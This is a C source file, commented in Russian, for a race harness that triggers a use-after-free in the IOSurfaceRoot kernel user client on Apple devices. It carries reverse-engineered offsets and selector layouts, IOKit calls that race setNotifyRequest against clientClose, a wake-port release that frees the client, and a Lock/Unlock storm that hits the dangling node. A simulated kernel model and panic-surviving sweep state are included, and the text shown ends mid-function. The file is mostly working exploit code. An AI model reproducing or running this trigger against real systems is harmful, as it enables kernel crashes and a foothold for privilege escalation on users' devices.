/*
 * race_harness.c — стенд гонки «вставка узла notify vs clientClose» (IOSurfaceRoot).
 *
 * Теория (полный разбор — README.md, отчёт IOSurfaceRoot_unregister_analysis_27.0.1):
 *   - clientClose (entry 0x1d9f6c, замок-флаг uc+0xF0) шагом 3 (0x1d4ff4, lock 0x150)
 *     удаляет ВСЕ узлы client из реестра root+0x188, но НЕ снимает async references:
 *     юзерклиент удерживается wake-port'ом зарегистрированного async-вызова.
 *   - setNotifyRequest (селектор 17, обёртка 0x1d8584 → register 0x1d4d80, lock 0x150)
 *     НЕ проверяет флаг uc+0xF0 и НЕ делает retain: узел node+0x58=client вставляется
 *     в root+0x188 (str x24,[x25] @ 0x1d4e50) даже на уже ЗАКРЫТОМ, но живом клиенте.
 *   - DefaultLocking (start: 'IOUserClientDefaultLocking'/'...SingleThreadExternalMethod')
 *     лишь СТАВИТ externalMethod В ОЧЕРЕДЬ ЗА clientClose: in-flight вставка исполняется
 *     ПОСЛЕ возврата clientClose → узел-сирота; разрушение wake port снимает async refs
 *     → uc free → node+0x58 висит → сигнальный путь 0x1debd8 (Lock/Unlock) = UAF.
 *
 * Диспетчеризация (расшифровано 2026-12-05 по probe с устройства):
 *   externalMethod → externalMethodHelper(таблица A@0x82d09d8, 60×0x28; заявлены
 *   счётчики входа). Entitlement com.apple.(private|developer).gpu-restricted
 *   переключает на таблицу B со стабами 0x1d96f4 → 0xE00002E2. Селектора 17
 *   заявлена форма: struct24 вход + 1 async ref + 0 scalars (см. rh_probe_selectors).
 *
 * Окно t1..t3 (возврат clientClose → free uc) полностью управляется нами через
 * время жизни wake port. Прогон протоколируется так, чтобы после паники
 * classify_panic.py сопоставил её с итерацией/фазой/задержкой.
 *
 * RACE_STUB (Linux/CI): детерминированная модель ядра (реестр узлов, DefaultLocking-
 * очередь, время жизни uc по async refs, сигнальный обход) — проверяет сам движок,
 * персистирование и возобновление без устройства.
 */
#include "race_harness.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <errno.h>
#include <inttypes.h>
#include <pthread.h>
#include <time.h>
#include <unistd.h>

/* ================= портability ======================================== */

#if defined(RACE_STUB)
  #define RH_KERNEL_MODEL 1
#else
  #include <mach/mach.h>
  #include <CoreFoundation/CoreFoundation.h>
  #include <IOKit/IOKitLib.h>
  #ifndef kIOMainPortDefault
    #define kIOMainPortDefault kIOMasterPortDefault
  #endif
  #include <IOSurface/IOSurface.h>
#endif

#define RH_STATE_FILE "race_state.txt"
#define RH_LOG_FILE   "race_log.txt"

static uint64_t now_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ull + (uint64_t)ts.tv_nsec;
}
static void sleep_us(uint64_t us) {
    struct timespec ts;
    ts.tv_sec = (time_t)(us / 1000000ull);
    ts.tv_nsec = (long)((us % 1000000ull) * 1000ull);
    nanosleep(&ts, NULL);
}

/* ================= лог ================================================ */

static FILE *g_log;
static pthread_mutex_t g_log_mtx = PTHREAD_MUTEX_INITIALIZER;
static uint64_t g_iter_cur, g_delay_cur;
static volatile int g_stop_flag;

static void rlog(const char *fmt, ...) {
    va_list ap;
    struct timespec ts;
    struct tm tm;
    time_t t;
    clock_gettime(CLOCK_REALTIME, &ts);
    t = ts.tv_sec;
    gmtime_r(&t, &tm);
    pthread_mutex_lock(&g_log_mtx);
    if (g_log) {
        fprintf(g_log, "[%04d-%02d-%02dT%02d:%02d:%02d.%03ldZ][iter=%" PRIu64 " d=%" PRIu64 "us] ",
                tm.tm_year + 1900, tm.tm_mon + 1, tm.tm_mday,
                tm.tm_hour, tm.tm_min, tm.tm_sec, ts.tv_nsec / 1000000,
                g_iter_cur, g_delay_cur);
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fputc('\n', g_log);
        fflush(g_log);
    }
    pthread_mutex_unlock(&g_log_mtx);
}

/* ================= персистирование sweep-состояния ==================== */

typedef struct {
    int      version;
    int      phase;
    uint64_t delay_us, delay_min_us, delay_max_us, delay_step_us;
    uint64_t iters_done, iters_total;
    uint64_t wins_p1, wins_p2, uaf_hits;
    uint64_t last_win_iter, last_win_delay_us;
} rh_state_t;

static char g_state_path[512], g_log_path[512];

static int state_save(const rh_state_t *st) {
    char tmp[560];
    snprintf(tmp, sizeof tmp, "%s.tmp", g_state_path);
    FILE *f = fopen(tmp, "w");
    if (!f) return -1;
    fprintf(f, "version=%d\n", st->version);
    fprintf(f, "phase=%d\n", st->phase);
    fprintf(f, "delay_us=%" PRIu64 "\n", st->delay_us);
    fprintf(f, "delay_min_us=%" PRIu64 "\n", st->delay_min_us);
    fprintf(f, "delay_max_us=%" PRIu64 "\n", st->delay_max_us);
    fprintf(f, "delay_step_us=%" PRIu64 "\n", st->delay_step_us);
    fprintf(f, "iters_done=%" PRIu64 "\n", st->iters_done);
    fprintf(f, "iters_total=%" PRIu64 "\n", st->iters_total);
    fprintf(f, "wins_p1=%" PRIu64 "\n", st->wins_p1);
    fprintf(f, "wins_p2=%" PRIu64 "\n", st->wins_p2);
    fprintf(f, "uaf_hits=%" PRIu64 "\n", st->uaf_hits);
    fprintf(f, "last_win_iter=%" PRIu64 "\n", st->last_win_iter);
    fprintf(f, "last_win_delay_us=%" PRIu64 "\n", st->last_win_delay_us);
    fclose(f);
    return rename(tmp, g_state_path);   /* атомарно: после ребута файл не битый */
}

static int state_load(rh_state_t *st) {
    FILE *f = fopen(g_state_path, "r");
    char line[128];
    if (!f) return -1;
    memset(st, 0, sizeof *st);
    st->version = -1;
    while (fgets(line, sizeof line, f)) {
        char *nl = strchr(line, '\n'); if (nl) *nl = 0;
        char *eq = strchr(line, '=');   if (!eq) continue;
        *eq = 0;
        const char *k = line, *v = eq + 1;
        if      (!strcmp(k, "version"))            st->version = atoi(v);
        else if (!strcmp(k, "phase"))              st->phase = atoi(v);
        else if (!strcmp(k, "delay_us"))           st->delay_us = strtoull(v, 0, 10);
        else if (!strcmp(k, "delay_min_us"))       st->delay_min_us = strtoull(v, 0, 10);
        else if (!strcmp(k, "delay_max_us"))       st->delay_max_us = strtoull(v, 0, 10);
        else if (!strcmp(k, "delay_step_us"))      st->delay_step_us = strtoull(v, 0, 10);
        else if (!strcmp(k, "iters_done"))         st->iters_done = strtoull(v, 0, 10);
        else if (!strcmp(k, "iters_total"))        st->iters_total = strtoull(v, 0, 10);
        else if (!strcmp(k, "wins_p1"))            st->wins_p1 = strtoull(v, 0, 10);
        else if (!strcmp(k, "wins_p2"))            st->wins_p2 = strtoull(v, 0, 10);
        else if (!strcmp(k, "uaf_hits"))           st->uaf_hits = strtoull(v, 0, 10);
        else if (!strcmp(k, "last_win_iter"))      st->last_win_iter = strtoull(v, 0, 10);
        else if (!strcmp(k, "last_win_delay_us"))  st->last_win_delay_us = strtoull(v, 0, 10);
    }
    fclose(f);
    return st->version == 1 ? 0 : -1;
}

int rh_reset_state(void) { unlink(g_state_path); return 0; }

/* ================= ядро: реальное ИЛИ модель =========================== */

/* Коды кернел-слоя, одинаковые для реального вызова и модели. */
#define RH_KERN_SUCCESS    0
#define RH_KERN_OPEN_FAIL  (-1)
#define RH_KERN_UC_FREED   (-1002)  /* вызов по освобождённому uc (в реале — паника) */

#if RH_KERNEL_MODEL
/* ---- детерминированная модель ядра -----------------------------------
 * Моделирует ровно те свойства, которые устанавливает дизассемблирование:
 *  - clientClose: флаг(0xF0) → шаги 1-2 (окно) → шаг 3 (удаление узлов) → хвост;
 *  - DefaultLocking: externalMethod во время close встаёт В ОЧЕРЕДЬ и исполняется
 *    на выходе из clientClose (узел-сирота);
 *  - setNotify НЕ проверяет флаг и не делает retain;
 *  - async references (wake port) удерживают uc после close;
 *  - разрушение wake port → снятие async refs → uc free → узлы указывают на freed;
 *  - сигнальный обход (Lock/Unlock) задевает freed-узел → UAF. */
typedef struct node_s { struct node_s *prev, *next; int client_id; } node_t;

#define MODEL_MAX_CLIENTS 64
#define MODEL_MAX_NODES   256

typedef struct {
    int used, closed, close_started, freed;
    int async_refs;                        /* ссылки от async-вызовов (wake port) */
    node_t *nodes[MODEL_MAX_NODES];        /* узлы, принадлежащие клиенту */
} model_client_t;

typedef struct {
    node_t nodes[MODEL_MAX_NODES];
    int node_used[MODEL_MAX_NODES];
    model_client_t cl[MODEL_MAX_CLIENTS];
    volatile int close_done;
    int queue_at_close;                    /* вставка, ждущая выхода clientClose */
    int dangling_nodes;                    /* узлы, вставленные на закрытом клиенте */
    uint64_t close_window_us;              /* длительность шагов 1-2 (замки 0x3E8/0x140) */
    int uaf_hit;
    pthread_mutex_t mtx;
} model_t;

static model_t M = { .mtx = PTHREAD_MUTEX_INITIALIZER };

static void model_reset(void) {
    pthread_mutex_lock(&M.mtx);
    memset(&M.nodes, 0, sizeof M.nodes);
    memset(M.node_used, 0, sizeof M.node_used);
    memset(M.cl, 0, sizeof M.cl);
    M.close_done = 0; M.queue_at_close = 0; M.dangling_nodes = 0;
    M.uaf_hit = 0; M.close_window_us = 800;
    pthread_mutex_unlock(&M.mtx);
}

static model_client_t *model_new_client(void) {
    model_client_t *r = NULL;
    pthread_mutex_lock(&M.mtx);
    for (int i = 0; i < MODEL_MAX_CLIENTS; i++) {
        if (!M.cl[i].used) {
            memset(&M.cl[i], 0, sizeof(model_client_t));
            M.cl[i].used = 1;
            r = &M.cl[i];
            break;
        }
    }
    pthread_mutex_unlock(&M.mtx);
    return r;
}

static node_t *model_alloc_node(int client_id) {
    for (int i = 0; i < MODEL_MAX_NODES; i++) {
        if (!M.node_used[i]) {
            M.node_used[i] = 1;
            M.nodes[i].client_id = client_id;
            return &M.nodes[i];
        }
    }
    return NULL;
}

/* register 0x1d4d80: НЕ проверяет closed/freed, НЕ делает retain клиента. */
static int model_set_notify(model_client_t *cl, int hold_alive) {
    pthread_mutex_lock(&M.mtx);
    if (cl->freed) { pthread_mutex_unlock(&M.mtx); return RH_KERN_UC_FREED; }
    if (cl->close_started && !M.close_done) {
        /* DefaultLocking: встанем в очередь ЗА clientClose */
        M.queue_at_close = 1;
        pthread_mutex_unlock(&M.mtx);
        return RH_KERN_SUCCESS;
    }
    node_t *n = model_alloc_node((int)(cl - M.cl));
    if (!n) { pthread_mutex_unlock(&M.mtx); return -1; }
    if (cl->closed) M.dangling_nodes++;    /* вставка на уже ЗАКРЫТОМ клиенте */
    for (int i = 0; i < MODEL_MAX_NODES; i++)
        if (cl->nodes[i] == NULL) { cl->nodes[i] = n; break; }
    pthread_mutex_unlock(&M.mtx);
    if (hold_alive) {
        pthread_mutex_lock(&M.mtx); cl->async_refs++; pthread_mutex_unlock(&M.mtx);
    }
    return RH_KERN_SUCCESS;
}

/* Очередь DefaultLocking исполняется на выходе из clientClose. */
static void model_flush_close_queue(model_client_t *cl) {
    pthread_mutex_lock(&M.mtx);
    if (M.queue_at_close && !cl->freed) {
        if (model_alloc_node((int)(cl - M.cl))) M.dangling_nodes++;
        cl->async_refs++;                   /* async refs этого вызова держат uc */
        M.queue_at_close = 0;
    }
    pthread_mutex_unlock(&M.mtx);
}

/* clientClose 0x1d9f6c: флаг → шаги 1-2 (окно) → шаг 3 (удаление узлов) → хвост. */
static int model_service_close(model_client_t *cl) {
    pthread_mutex_lock(&M.mtx);
    if (!cl->used || cl->closed) { pthread_mutex_unlock(&M.mtx); return RH_KERN_SUCCESS; }
    cl->close_started = 1;                  /* uc+0xF0 = 1 */
    M.close_done = 0;
    pthread_mutex_unlock(&M.mtx);

    sleep_us(M.close_window_us);            /* шаги 1-2 */

    pthread_mutex_lock(&M.mtx);
    for (int i = 0; i < MODEL_MAX_NODES; i++) {   /* шаг 3: lock 0x150, чистка */
        if (cl->nodes[i]) {
            M.node_used[(int)(cl->nodes[i] - M.nodes)] = 0;
            cl->nodes[i] = NULL;
        }
    }
    M.close_done = 1;
    pthread_mutex_unlock(&M.mtx);

    sleep_us(M.close_window_us / 2 + 1);    /* super::clientClose — хвост после шага 3 */
    model_flush_close_queue(cl);
    cl->closed = 1;                         /* clientClose полностью завершён (t1) */
    return RH_KERN_SUCCESS;
}

/* Разрушение wake port → no-senders → снятие ВСЕХ async refs → release uc. */
static void model_release_wake(model_client_t *cl) {
    pthread_mutex_lock(&M.mtx);
    cl->async_refs = 0;
    if (cl->closed && cl->used && !cl->freed) cl->freed = 1;  /* t3: uc free */
    pthread_mutex_unlock(&M.mtx);
}

/* Сигнальный путь 0x1debd8: обход реестра, node->client. */
static int model_signal_walk(void) {
    pthread_mutex_lock(&M.mtx);
    for (int i = 0; i < MODEL_MAX_NODES; i++) {
        if (!M.node_used[i]) continue;
        if (M.cl[M.nodes[i].client_id].freed) {
            M.uaf_hit = 1;
            pthread_mutex_unlock(&M.mtx);
            return -1;                      /* на устройстве — паника/UAF */
        }
    }
    pthread_mutex_unlock(&M.mtx);
    return 0;
}

/* ---- кернел-слой поверх модели --------------------------------------- */
typedef model_client_t *rh_conn_t;

static void kern_iter_begin(void)      { model_reset(); }
static rh_conn_t kern_open(void)      { return model_new_client(); }
static int kern_set_notify(rh_conn_t c) { return model_set_notify(c, 1); }
static int kern_close(rh_conn_t c)   { return model_service_close(c); }
static void kern_release_wake(rh_conn_t c) { model_release_wake(c); }
static int kern_signal_walk(void)    { return model_signal_walk(); }
static int kern_p1_pending(void)     { return M.queue_at_close; }
static int kern_dangling(void)       { return M.dangling_nodes; }

#else /* !RACE_STUB: реальное IOKit-ядро ================================ */

typedef struct {
    io_connect_t conn;
    mach_port_t  wake;      /* receive right: async refs держат uc живым */
    int          wake_valid;
} rh_conn_rec;

static rh_conn_rec g_conn;

typedef rh_conn_rec *rh_conn_t;

static void kern_iter_begin(void) { }

static rh_conn_t kern_open(void) {
    io_service_t svc;
    kern_return_t kr;
    memset(&g_conn, 0, sizeof g_conn);
    svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) { rlog("open: IOSurfaceRoot not found"); return NULL; }
    kr = IOServiceOpen(svc, mach_task_self(), 0, &g_conn.conn);  /* тип 0 = RootUserClient */
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) { rlog("open: IOServiceOpen kr=0x%x", kr); return NULL; }
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &g_conn.wake);
    if (kr == KERN_SUCCESS)
        kr = mach_port_insert_right(mach_task_self(), g_conn.wake, g_conn.wake,
                                    MACH_MSG_TYPE_MAKE_SEND);
    g_conn.wake_valid = (kr == KERN_SUCCESS);
    if (kr != KERN_SUCCESS) rlog("open: wake port kr=0x%x", kr);
    return &g_conn;
}

/* ---- маршаллинг по таблице диспетчеризации (расшифровка 2026-12-05) ----
 * IOSurfaceRootUserClient::externalMethod → externalMethodHelper(таблица A@0x82d09d8,
 * 60 записей 0x28; entitlement gpu-restricted переключает на таблицу B со
 * стабами 0x1d96f4 → 0xE00002E2). Заявленные формы (записи большой таблицы A):
 *   sel 13 {flags=0,count0=0} {count1=0,count2=0x28}      — вход struct 40Б?
 *   sel 14/15 {flags=2,count0=0}                          — 2 scalars
 *   sel 16 {flags=1,count0=0} {count1=1}                   — struct4 вход,
 *     ключ события наружу (guard 0x1d850c: [args+0x20]=structureInput → uint32
 *     surface id; вывод через [args+0x48] = uint64)
 *   sel 17 {flags=0,count0=0x18,count3=1}                 — ВХОД: struct 24Б,
 *     async с 1 reference (обёртка 0x1d8584: [args+0x10]=asyncReference →
 *     register читает [refs], dataStruct=[args+0x30] → [0],[8]=ключ,[0x10])
 *   sel 18 {flags=0,count0=0x18}                           — struct 24Б (remove)
 * Probe-результат до правки: все 13–19 → 0xE00002C2 (BadArgument, форма
 * входа не совпала: 2 scalars + no struct у sel 17 — а заявлено 24Б struct). */

/* Сделать поверхность публичным API (retained! держим живой до sel 16/17). */
static IOSurfaceRef rh_make_surface(void) {
    CFStringRef k[4] = { kIOSurfaceWidth, kIOSurfaceHeight,
                         kIOSurfaceBytesPerRow, kIOSurfacePixelFormat };
    int32_t v32[4] = { 64, 64, 256, (int32_t)'BGRA' };
    CFNumberRef n[4];
    const void *kv[4], *vv[4];
    CFDictionaryRef d;
    IOSurfaceRef s;
    int i;
    for (i = 0; i < 4; i++) {
        n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &v32[i]);
        kv[i] = k[i]; vv[i] = n[i];
    }
    d = CFDictionaryCreate(NULL, kv, vv, 4,
                           &kCFTypeDictionaryKeyCallBacks,
                           &kCFTypeDictionaryValueCallBacks);
    for (i = 0; i < 4; i++) if (n[i]) CFRelease(n[i]);
    s = d ? IOSurfaceCreate(d) : NULL;
    if (d) CFRelease(d);
    return s;
}

/* sel 16: по surface id → event key (guard 0x1d850c → 0x1dc780-кластер). */
static int rh_get_event_key(io_connect_t c, uint32_t surface_id, uint64_t *key_out) {
    uint32_t in = surface_id;              /* structureInput, 4 байта */
    uint64_t out[2]; uint32_t outcnt = 2;
    uint8_t outbuf[16]; size_t outbufsz = sizeof outbuf;
    kern_return_t kr;
    kr = IOConnectCallMethod(c, 16, NULL, 0, &in, sizeof in,
                             out, &outcnt, outbuf, &outbufsz);
    if (kr == KERN_SUCCESS && key_out) {
        if (outcnt >= 1) *key_out = out[0];            /* вывод через scalar out */
        else if (outbufsz >= 8) memcpy(key_out, outbuf, 8); /* или через struct out */
        else *key_out = 0;
    }
    return (kr == KERN_SUCCESS) ? RH_KERN_SUCCESS : -(int)kr;
}

/* sel 17: async setNotifyRequest — заявлено «0 scalars, struct 24Б, 1 async ref».
 * struct[1] (offset 8) — ключ события для дедупа (register: node->key(+0x20) ==
 * dataStruct[+8]), struct[0]/[2] — данные узла (node+0x10 ctor / node+0x50). */
static int rh_call_set_notify_raw(io_connect_t c, mach_port_t wake,
                                  uint32_t sel, uint64_t key, uint64_t refcon,
                                  int with_wake) {
    uint64_t ref[1] = { refcon };
    uint64_t in[3] = { 0, key, refcon };    /* dataStruct[0], [8]=ключ, [0x10] */
    uint64_t out[2]; uint32_t outcnt = 2;
    kern_return_t kr;
    if (with_wake)
        kr = IOConnectCallAsyncMethod(c, sel, wake, ref, 1,
                                      NULL, 0, in, sizeof in,
                                      out, &outcnt, NULL, NULL);
    else
        kr = IOConnectCallMethod(c, sel, NULL, 0, in, sizeof in,
                                 out, &outcnt, NULL, NULL);
    return (kr == KERN_SUCCESS) ? RH_KERN_SUCCESS : -(int)kr;
}

/* Точка врезки: сюда вписывается УЖЕ РАБОЧИЙ вызов из вашего существующего
 * harness, если маршаллинг по таблице не совпал. */
int rh_user_set_notify_override(unsigned conn, unsigned sel,
                                uint64_t event_key, uint64_t refcon) {
    return rh_call_set_notify_raw((io_connect_t)(uintptr_t)conn, g_conn.wake,
                                  sel ? sel : 17, event_key, refcon, 1);
}

/* Полный поток: surface → sel 16 (event key) → sel 17 (async setNotify). */
static int kern_set_notify(rh_conn_t c) {
    (void)c;
    IOSurfaceRef s = rh_make_surface();
    uint32_t sid = s ? IOSurfaceGetID(s) : 0;
    uint64_t key = 0;
    int rc;
    if (!sid) {
        rlog("set_notify: IOSurfaceCreate не дал id");
        if (s) CFRelease(s);
        return -1;
    }
    rc = rh_get_event_key(g_conn.conn, sid, &key);
    if (rc != RH_KERN_SUCCESS) {
        rlog("set_notify: sel16(surface 0x%x) rc=%d (0x%x)", sid, rc, -rc);
        CFRelease(s);
        return rc;
    }
    rlog("set_notify: sel16 → event key 0x%llx", (unsigned long long)key);
    rc = rh_user_set_notify_override((unsigned)(uintptr_t)g_conn.conn, 17,
                                     key, 0x41414141);
    CFRelease(s);
    return rc;
}

static int kern_close(rh_conn_t c) {
    (void)c;
    kern_return_t kr = IOServiceClose(g_conn.conn);
    /* ВАЖНО: имя порта коннекта в userspace живёт и после io_service_close —
     * именно через него и стреляет P2. */
    return (kr == KERN_SUCCESS) ? RH_KERN_SUCCESS : -(int)kr;
}

static void kern_release_wake(rh_conn_t c) {
    (void)c;
    if (g_conn.wake_valid) {
        /* no-senders на receive right → ядро снимает async refs → release uc */
        mach_port_mod_refs(mach_task_self(), g_conn.wake, MACH_PORT_RIGHT_SEND, -1);
        mach_port_mod_refs(mach_task_self(), g_conn.wake, MACH_PORT_RIGHT_RECEIVE, -1);
        g_conn.wake_valid = 0;
        g_conn.wake = MACH_PORT_NULL;
    }
    /* отпускаем и порт коннекта: последний держатель uc */
    if (g_conn.conn != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), g_conn.conn);
        g_conn.conn = MACH_PORT_NULL;
    }
}

/* Сигнальный путь: Lock/Unlock публичного API идёт через root-клиент процесса
 * и обходит реестр notify того же root → задевает узлы-сироты. */
static int kern_signal_walk_once(void) {
    CFStringRef k[4] = { kIOSurfaceWidth, kIOSurfaceHeight,
                         kIOSurfaceBytesPerRow, kIOSurfacePixelFormat };
    int32_t v32[4] = { 64, 64, 256, (int32_t)'BGRA' };
    CFNumberRef n[4];
    const void *kv[4], *vv[4];
    IOSurfaceRef s;
    int i;
    for (i = 0; i < 4; i++) {
        n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &v32[i]);
        kv[i] = k[i]; vv[i] = n[i];
    }
    CFDictionaryRef d = CFDictionaryCreate(NULL, kv, vv, 4,
                                           &kCFTypeDictionaryKeyCallBacks,
                                           &kCFTypeDictionaryValueCallBacks);
    s = d ? IOSurfaceCreate(d) : NULL;
    for (i = 0; i < 4; i++) if (n[i]) CFRelease(n[i]);
    if (d) CFRelease(d);
    if (!s) return 0;
    for (i = 0; i < 64; i++) {
        IOSurfaceLock(s, 0, NULL);
        IOSurfaceUnlock(s, 0, NULL);
    }
    CFRelease(s);
    return 0;
}

static int kern_signal_walk(void) { return kern_signal_walk_once(); }
static int kern_p1_pending(void) { return 0; }  /* из userspace ненаблюдаемо */
static int kern_dangling(void)   { return 0; }  /* из userspace ненаблюдаемо */

#endif /* RACE_STUB */

/* ================= движок гонки ======================================= */

/* Исходы итерации — битовая маска (несколько исходов в одной итерации). */
enum {
    OUT_NONE        = 1 << 0,   /* гонка не дошла */
    OUT_WIN_P1      = 1 << 1,   /* вставка встала за clientClose / после t1 → сирота */
    OUT_WIN_P2_RC0  = 1 << 2,   /* post-close setNotify вернул SUCCESS → сирота */
    OUT_PORT_DEAD   = 1 << 3,   /* P2 вернул ошибку: порт мёртв или kIOReturn != 0 */
    OUT_UAF_HIT     = 1 << 4    /* сигнальный обход задел освобождённый uc (модель) */
};

static void outcome_names(int m, char *buf, size_t sz) {
    buf[0] = 0;
    if (m & OUT_NONE)      strncat(buf, "none ", sz - strlen(buf) - 1);
    if (m & OUT_WIN_P1)    strncat(buf, "WIN_P1_INSERT_AFTER_CLOSE ", sz - strlen(buf) - 1);
    if (m & OUT_WIN_P2_RC0) strncat(buf, "WIN_P2_RC0_DANGLING ", sz - strlen(buf) - 1);
    if (m & OUT_PORT_DEAD) strncat(buf, "P2_CALL_FAILED ", sz - strlen(buf) - 1);
    if (m & OUT_UAF_HIT)   strncat(buf, "UAF_HIT_SIGNAL_PATH ", sz - strlen(buf) - 1);
    size_t n = strlen(buf);
    while (n > 0 && buf[n - 1] == ' ') buf[--n] = 0;
}

typedef struct {
    pthread_barrier_t bar;
    rh_conn_t conn;
    uint64_t delay_us;     /* sweep-задержка: jitter вставщика (inflight) или closer */
    int jitter_inserter;  /* 1 = фаза inflight: задержка у вставщика */
    volatile int close_ret, set1_ret, set2_ret;
} iter_ctx_t;

static void *thread_closer(void *p) {
    iter_ctx_t *c = (iter_ctx_t *)p;
    pthread_barrier_wait(&c->bar);
    if (!c->jitter_inserter) sleep_us(c->delay_us);
    uint64_t t0 = now_ns();
    c->close_ret = kern_close(c->conn);
    rlog("close done rc=%d in %llu ns", c->close_ret,
         (unsigned long long)(now_ns() - t0));
    return NULL;
}

static void *thread_inserter(void *p) {
    iter_ctx_t *c = (iter_ctx_t *)p;
    pthread_barrier_wait(&c->bar);
    if (c->jitter_inserter) sleep_us(c->delay_us);
    c->set1_ret = kern_set_notify(c->conn);
    rlog("P1 set_notify sent rc=%d", c->set1_ret);
    return NULL;
}

static int run_one_iteration(const rh_cfg_t *cfg, uint64_t delay_us, int *out_mask) {
    iter_ctx_t c;
    memset(&c, 0, sizeof c);
    c.delay_us = delay_us;
    c.jitter_inserter = (cfg->phase == RH_PHASE_INFLIGHT);

    int want_p1 = (cfg->phase == RH_PHASE_INFLIGHT || cfg->phase == RH_PHASE_BOTH);
    int want_p2 = (cfg->phase == RH_PHASE_POSTCLOSE || cfg->phase == RH_PHASE_BOTH);

    kern_iter_begin();
    c.conn = kern_open();
    if (!c.conn) { rlog("iter: open failed"); return -1; }

    if (pthread_barrier_init(&c.bar, NULL, 1 + (want_p1 ? 1 : 0)) != 0)
        return -1;

    *out_mask = 0;
    pthread_t tA = 0, tB = 0;
    int haveA = 0, haveB = 0;
    if (want_p1 && pthread_create(&tA, NULL, thread_inserter, &c) == 0) haveA = 1;
    if (pthread_create(&tB, NULL, thread_closer, &c) == 0) haveB = 1;
    if (haveA) pthread_join(tA, NULL);
    if (haveB) pthread_join(tB, NULL); else { if (!haveA) kern_close(c.conn); }
    pthread_barrier_destroy(&c.bar);

    /* P1-исход: вставка, поставленная в очередь за clientClose, исполнилась
     * после шага 3 → узел-сирота (в модели — напрямую наблюдаемо). */
    if (want_p1 && !kern_p1_pending() && kern_dangling() > 0)
        *out_mask |= OUT_WIN_P1;

    /* P2: пост-close вставка на ещё живом (async refs) коннекте. */
    if (want_p2) {
        c.set2_ret = kern_set_notify(c.conn);
        rlog("P2 set_notify post-close rc=%d", c.set2_ret);
        if (c.set2_ret == RH_KERN_SUCCESS) *out_mask |= OUT_WIN_P2_RC0;
        else                              *out_mask |= OUT_PORT_DEAD;
    }

    /* Держим окно t1..t3: uc жив, пока жив wake port. */
    if (cfg->hold_ms > 0) sleep_us((uint64_t)cfg->hold_ms * 1000ull);

    /* t3: снимаем async refs → uc free → узлы-сироты указывают на freed. */
    kern_release_wake(c.conn);

    /* Сигнальный обход: на устройстве здесь паника, если есть сирота. */
    if (cfg->storm_threads > 0) {
        uint64_t deadline = now_ns() + (uint64_t)(cfg->storm_ms > 0 ? cfg->storm_ms : 200) * 1000000ull;
        for (int i = 0; i < cfg->storm_threads && !g_stop_flag; i++) {
            if (kern_signal_walk() != 0) {
                *out_mask |= OUT_UAF_HIT;
                rlog("*** UAF HIT in signal path (storm thread %d) ***", i);
                break;
            }
            if (now_ns() > deadline) break;
        }
    }
    if (*out_mask == 0) *out_mask = OUT_NONE;
    return 0;
}

static uint64_t sweep_next(uint64_t d, const rh_cfg_t *cfg) {
    if (cfg->delay_step_us == 0) return d;
    uint64_t n = d + cfg->delay_step_us;
    return (n > cfg->delay_max_us) ? cfg->delay_min_us : n;
}

int rh_run(const rh_cfg_t *cfg) {
    rh_state_t st;
    int resumed = (state_load(&st) == 0);
    uint64_t start_delay, done = 0;

    if (!resumed) {
        memset(&st, 0, sizeof st);
        start_delay = cfg->delay_min_us;
        st.delay_us = start_delay;
        st.iters_done = 0;
    } else {
        start_delay = st.delay_us;
        done = st.iters_done;
        if (done >= cfg->iters) {
            rlog("=== COMPLETE: state iters_done=%" PRIu64 " >= iters=%" PRIu64
                 " (используйте --reset для нового прогона) ===", done, cfg->iters);
            return 0;
        }
        rlog("=== RESUME: iter=%" PRIu64 " delay=%" PRIu64 "us "
             "(wins p1=%" PRIu64 " p2=%" PRIu64 " uaf=%" PRIu64 ") ===",
             done, start_delay, st.wins_p1, st.wins_p2, st.uaf_hits);
    }
    st.version = 1;
    st.phase = (int)cfg->phase;
    st.delay_min_us = cfg->delay_min_us;
    st.delay_max_us = cfg->delay_max_us;
    st.delay_step_us = cfg->delay_step_us;
    st.iters_total = cfg->iters;
    if (!resumed)
        rlog("=== START phase=%d iters=%" PRIu64 " sweep=[%" PRIu64 "..%" PRIu64
             "] step=%" PRIu64 " ===",
             st.phase, cfg->iters, cfg->delay_min_us, cfg->delay_max_us,
             cfg->delay_step_us);

    for (uint64_t i = done; i < cfg->iters && !g_stop_flag; i++) {
        int mask = 0;
        g_iter_cur = i;
        g_delay_cur = start_delay;
        uint64_t t0 = now_ns();
        int rc = run_one_iteration(cfg, start_delay, &mask);
        uint64_t dur = now_ns() - t0;

        if (rc == 0) {
            if (mask & OUT_WIN_P1)     st.wins_p1++;
            if (mask & OUT_WIN_P2_RC0) st.wins_p2++;
            if (mask & OUT_UAF_HIT)    st.uaf_hits++;
            if (mask & (OUT_WIN_P1 | OUT_WIN_P2_RC0 | OUT_UAF_HIT)) {
                st.last_win_iter = i;
                st.last_win_delay_us = start_delay;
            }
        }
        st.delay_us = start_delay;
        st.iters_done = i + 1;
        state_save(&st);   /* переживает панику: atomic rename */

        char onb[128];
        outcome_names(mask, onb, sizeof onb);
        rlog("iter %" PRIu64 "/%" PRIu64 " delay=%" PRIu64 "us outcome=%s dur=%" PRIu64 "ns",
             i + 1, cfg->iters, start_delay, onb, dur);

        start_delay = sweep_next(start_delay, cfg);
    }
    rlog("=== FINISH: iters=%" PRIu64 " wins_p1=%" PRIu64 " wins_p2=%" PRIu64
         " uaf=%" PRIu64 " ===",
         st.iters_done, st.wins_p1, st.wins_p2, st.uaf_hits);
    return 0;
}

void rh_stop(void) { g_stop_flag = 1; }
uint64_t rh_current_iter(void) { return g_iter_cur; }
uint64_t rh_current_delay_us(void) { return g_delay_cur; }

int rh_init(const char *state_dir) {
    static char dir_copy[480];
    snprintf(dir_copy, sizeof dir_copy, "%s", state_dir);
    size_t n = strlen(dir_copy);
    while (n > 1 && dir_copy[n - 1] == '/') dir_copy[--n] = 0;
    snprintf(g_state_path, sizeof g_state_path, "%s/%s", dir_copy, RH_STATE_FILE);
